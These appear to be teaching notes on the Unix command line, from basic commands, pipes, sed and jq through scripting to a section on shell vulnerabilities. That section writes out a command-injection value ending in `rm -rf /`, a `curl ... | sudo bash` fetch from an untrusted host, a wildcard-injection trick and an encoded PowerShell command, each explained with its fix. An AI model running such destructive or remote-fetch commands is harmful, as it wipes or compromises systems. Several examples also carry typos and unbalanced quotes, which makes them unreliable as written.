# Command Line

## History

- **1950s - batch:** cards in, printed output hours later. Nothing to type at.
- **1960s-80s - terminal:** time-sharing; Unix(1969) added the shell and pipe.
- **1980s-90s - GUI:** the WIMP / desktop metaphor - windows, icons, menus, pointer - then Windows 95 hid the prompt.
- **2000s-now - the CLI returns:** the Internet runs on headless servers.

*The GUI won the desktop. Servers rarely have GUI*
**WHY?**
Desktop GUIs use up resources that servers might need. People that operate servers should be familiar with using the command line.

## Why use the command line?

- **It composes.** Small tools joined by pipes do work no single program was written for.
- **It is complete.** A GUI shows the options in its menus; \
the CLI shows all of them, scripting ones included.
- **It is repeatable.** A script runs the same way twices; \
clicks have to be remembered.
- **It is where the work is.** Servers are headless, reached over SSH, and all that is left when a GUI will not start.

*It is also stable: the same commands on Linux, macOS, and WSL, little changed since the 1970s.

## CLI Ecosystems
- **The Unix Family:** one shell language, several shells
    - **Bash:** POSIX `sh` plus extracs (arrays, [[]]); the defaults on most Linux
    - **Zsh:** the same language with more to configure; te defaults on macOS
- **The Windows family:** the administration shell; its pipe carries **.NET objects**, not text
- **CMD:** legacy and unmaintained, not deprecated
- **WSL:** Bash/Zsh run in a Linux system inside Windows

- **Not shells:** cloud CLIs (`aws`, `az`) and language REPLs (`python`, `node`)

## Useful Commands

### Navigation & File Manipulation

| **Action**            | **Bash/Zsh**       |
| :---                  | :---               |
| Print Directory       | `pwd`              |
| List Files            | `ls`               |
| List Hidden Files     | `ls -a`            |
| Change Dir            | `cd`               |
| Create File           | `touch <file>`     |
| Copy                  | `cp`               |
| Move/Rename           | `mv`               |
| Delete                | `rm`               |
| Force Delete          | `rm -rf`           |
| **Shows the manual**  | `man <command>`    |
| History               | `history`          |
|                       | CTRL+R for reverse |
|                       | search in history  |

Convenience funtionality (auto-complete with TAB, auto-correct, history search) depends on which shell and version you use.

### Reading & Searching

| **Action**            | **Bash/Zsh**              |
| :---                  | :---                      |
| Read content          | `cat`                     |
| Pager                 | `less`                    |
| First N lines         | `head -n 10`              |
| Last N lines          | `tail -n 10`              |
| Live Log              | `tail -f`                 |
| Search Text           | `grep "<text>"`           |
| Find File by Name     | `find . -name "<name>"`   |
| Find File by Content  | `grep -R "<text>`         |

### find: Walking the Tree

- **By name and type:** `find .-name '*.tmp' -type f`
- **Depth limit:** `find . -maxdepth 2 -name '*.log`
- **Quote the pattern:**
    - `find . -name '*.log` 
    expands `*.tmp` in each directory find visits
    - `find . -name *.log`
    the shell expands it first against the current directory only
- **Act on the results:** `find . -name '*.tmp -exec rm {} \;`

### Pipes - The Glue of the Command Line `command1 | command2`
**Definition:** A mechanism that connects the output of one program to the input of another.
- **The Symbol:**: The vertical bar (`|`)
- **The Flow:** **stdout** of one command becomes **stdin** of the next.
- **The Unix Philosophy:** "Write programs that do one thing and do it well. Write programs to work together."
- **The Benefit:** No temporary files. Data flows in memory. All commands run in parallel.

### Redirection: `<`, `>`, `>>`, `2>`, `tee`
writes stdout to the file and truncates it first.
Careful: `cmd < out.txt > out.txt` always read an empty file
- `cmd >> out.file` appends instead.
- `cmd 2> err.txt` sends stderr to the file
- `find . -name '*.conf' 2>/dev/null`
keeps the matches and drops the permission errors.
- `cmd | tee log.txt`
writes the file and passes the stream on, so a long run can be watched and saved at the same time.

### A Pipeline Example
**Goal:** Find the 3 largest files in a directory

`ls -l | sort -nk5 | tail -n3`

1. `ls` generates the raw list
2. The pipe passes that list to `sort`
3. `sort` reorders the data
4. The pipe passes the sorted list to `tail`
5. `tail` discards everything except the final 3 lines

### Text Processing: `tr` and `sed`

| **Tool**  | **Mental Model**      | **Syntax**               |
| :---      | :---                  | :---                     |
| `tr`      | **The Char Swapper**  | `tr 'old' 'new'`         |
| `sed`     | **The Surgeon**       | `sed 's/find/replace/g'` |


### Text Processing: `cut` and `awk`

| **Tool**  | **Mental Model**      | **Syntax**            |
| :---      | :---                  | :---                  |
| `cut`     | **The Slicer**        | `cut -d"delim" -f#`   |
| `awk`     | **The Spreadsheet**   | `awk '{print $N}`     |

**cut vs awk:** use **cut** for simple delimiters (CSV). Use **awk** for messy output (like `ls` or `ps`) where spaces vary or to summarize.


### Regular Expressions (RE) Syntax

|                   | GNU Basic   | Extended RE |
| :---              | :---        | :---        |
| any characters    | `.`         | `.`         |
| start of line     | `^`         | `^`         |
| end of line       | `$`         | `$`         |
| any char in range | `[a-z]`     | `[a-z]`     |
| zero or more x    | `x*`        | `x*`        |
| one or more x     | `x\+`       | `x+`        |
| zero or one x     | `x\?`       | `x?`        |
| x or y            | `\(x\|y\)`  | `(x|y)`     |
| two to four of    | `x\{2,4\}`  | `x{2,4}`    |

`grep` and `sed` are basic unless told otherwise (`-E`)
`awk` is always extended.

### `sed`: Groups and Replacing

`sed -E 's/([0-9]{4})-([0-9]{2})-([0-9]{2})/\3.\2.\1./' dates.txt`
`2024-03-17 log line -> 17.03.2024 log line`

- `(...)` captures a group
- `\1` to `\9` put a group back

### `jq`: Querying JSON

`example.json`:
```json
{"items": [
    { "id": 1, "name": "alice", "status": "ok"},
    { "id": 2, "name": "bob",   "status": "failed"}
]}
```

- `jq . example.json` re-indents it, and fails on non-JSON
- `jq '.items[] | {id, name}` projects each element onto two fields; still JSON, so it pipes on
- `jq -r '.items[].name` prints bare strings, no quotes.
- `jq '.items[] | select(.status == "failed")'` keeps the whole matching element
- Windows: `ConvertFrom-Json` in, `ConvertTo-Jason` out.

### Hashing and the Trailing Newline

- `sha256sum file.txt` hashes the bytes of the file
- `echo "hello" | sha256sum` hashes the five characters *and* the newline that echo appends
- `echo -n "hello" | sha256sum` hashes the five characters alone
- So a checksum taken one way never matches on taken the other
- However, `cat file.txt | sha256sum` matches

### Loops: Iterating over items

- Structure: `for ... do ... done`
- Variable accessed via `$var`

> [!NOTE]
> ```sh
> for f in *.txt; do
>     mv "$f" "$f.bak"
> done
> ```

### Functions: Arguments and Parameters

- Arguemnts are unnamed
- Accessed by number ($1, $2)

```bash
#!/bin/bash
greet() {
    echo "Hello $1"
}
# Usage: greet "John"
```

## PowerShell

ugh

## Editors and Script Files

### CLI Text Editors: Nano, Vim

**The Challenge**: Editing files on a server without a GUI

| Nano | **The Beginner**. Modeless, like Nodepad, with instructions at the bottom (`^x` exits).
| Vim  | **The Standard**. Modal: "Insert Mode" types, "Command Mode", navigates. Extremely fast, and installed on 99% of servers.

Windows has no native *in-console* editor installed by default.

### Script Files: Storing and executing

| Shell     | Extension         | Header        | Execution Requirements |
| :---      | :---              | :---          | :-- |
| Bash      | `.sh` (optional)  | `#!/bin/bash` | **Permission: must be executable (run `chmod +x file.sh`). **Run:**must use `./file.sh` (security feature) |
| CMD       | `.bat`, `.cmd`    | `@echo off`   | **Run**: Type the filename (e.g., `run.bat`). |
| PowerShell| `.ps1`            | *None*        | **Policy**: blocked by default. **Run:** must use `.\file.ps1` |

### Script Files: The Shebang

- In Unix and Bash, the first line of a script tells the operating system which interpreter to use: `#!/bin/bash`
- Change it, e.g. to `#!/usr/bin/python`, and the file behaves like a Python script.

### Scripts: Exit Status and Substitution

- `echo $?` prints the status of the last command: `0` for success, anything else for failure
- `if grep -q pattern file; then echo "pattern found"; fi`
- `make && ./run.sh` runs the second only when the first succeeds
- `make || echo failed` runs the second only when the first fails
- `now=$(date)` runs the command first and substitutes its output, so the variable holds the command output as text.


## Vulnerabilities in the Command Line

### Injection and Unsafe Execution
**Unquoted Variable Expansion in Bash**
- Unquoted expansions undergo word splitting and pathname expansion; their contents are not reparsed as shell syntax
- **Vulnerable Code**: `rm $filename`
- **Malicious Input**: `filename='file.txt; rm -rf /'`
- **Result**: Spaces split the expansion into multiple arguments. `rm` interprets `-rf` as options and `/` as an operand
- **Fix**: `rm -- "$filename"` - quoting keeps the value as one argument; `--` prevents a leading `-` from being treated as an option.

### Injection: The "Curl | Bash" Anti-Pattern

`curl "http://untrusted.com/install.sh" | sudo bash`

- **The Risk**: You are executing code from the internet blindly.
- **The Fix**: Download it first, read the code, and then (maybe) execute it.

### Operational Security

#### History File Leaks

- Shells save command history to disk (e.g., `.bash_history`)
- **Danger:** Typing secrets in flags. `mysql -pSecret123`
- **Result:** Password is stored in plain text on the hard drive.
- **Fix:** Use interactive prompts or environment variables

#### Path Hijacking

- The `$PATH` variable controls where the shell looks for programs.
- **Danger:** Adding `.` (current directory) to the start of `$PATH` (or in the path at all).
- **Scenario:** Attacker puts a virus named `ls` in a shared folder. You type `ls`, and the virus runs instead of the real command

*Rule of Thumb: Never trust input, and never trust the current directory.

### Permission Laziness

#### The "chmod 777" trap
- **Action:** Granting Read/Write/Execute permissions to *Everyone* to fix a "permission denied" error
- **Risk:** Any user (or hacked web service) can overwrite your scripts
- **Scenario:** Attacker modifies a startup script. When you reboot, their malware runs with your admin privileges.

#### Running as Root
- **Principle of Least Privilege:** Always log in as a standard user; use `sudo` only when necessary.
- **The Typo Hazard:** `rm -rf / home/foo/bar` (the space after the slash deletes the entire root directory)

### Tricks and Obfuscation

**Unix: Wildcard Injection - Concept:** Filenames can look like flags

1. Attacker creates a file names `-rf`.
2. Admin runs `rm *` inside that folder.
3. Shell expands `*` to: `file1 subdir -rf`
4. Command becomes `rm file1 subdir -rf`
5. **Result:** `rm` forces a recursive delete instead of deleting the file name `-rf`

**PowerShell Obfuscation** - Attackers hide malicious code using Base64 to bypass text scanners.
`powershell.exe -EncodedCommand ZWNobyAiaGFja2VkIg==`

## Further Studies (Q&A)
- **Preventing wildcard injection (the rm * attack):** use -- to end option parsing before wildcards (rm -- *), or prefix with a path (rm -- ./*) so a filename like -rf can't be read as a flag. Also: check directory contents before running wildcard commands on untrusted/shared folders.

- **The "Curl | Bash" problem — a real example:** in late March 2024, a backdoor was implanted in popular Linux distributions using XZ Utils (CVE-2024-3094), which could potentially have become the biggest-ever attack on the Linux ecosystem, a malicious maintainer inserted the backdoor into the build scripts of a widely-distributed compression library over a period of years. If you must install via curl | bash: download the script first (don't pipe directly), read it before running, verify its checksum/signature against the publisher's official value, and run it in a disposable VM/container first if you're unsure. 
[kaspersky](https://www.kaspersky.com/blog/supply-chain-attacks-in-2024/52965/))

- **Why sudo is safer than root login, and audit trails:** sudo requires re-authenticating per command and can be scoped to specific commands per user, root login grants everything with no granularity. sudo writes each invocation to the system log (user, command, timestamp), creating an audit trail that attributes actions to the specific account that ran them, something a shared root login can't do.

